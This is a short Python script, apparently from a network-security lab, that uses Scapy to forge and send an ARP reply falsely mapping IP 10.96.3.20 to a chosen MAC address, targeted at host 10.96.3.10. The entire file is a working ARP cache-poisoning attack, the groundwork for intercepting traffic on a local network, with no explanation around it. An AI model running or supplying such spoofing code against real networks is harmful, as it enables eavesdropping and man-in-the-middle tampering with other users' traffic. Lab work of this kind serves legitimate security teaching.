#!/usr/bin/python3
from scapy.all import *

E = Ether(dst = '42:b5:d7:b6:2a:07', src = 'e6:f0:bd:4a:fd:5d')
A = ARP(op = 2, hwsrc = 'e6:f0:bd:4a:fd:5d', psrc = '10.96.3.20', hwdst = '42:b5:d7:b6:2a:07', pdst = '10.96.3.10')

pkt = E/A
pkt.show()
sendp(pkt)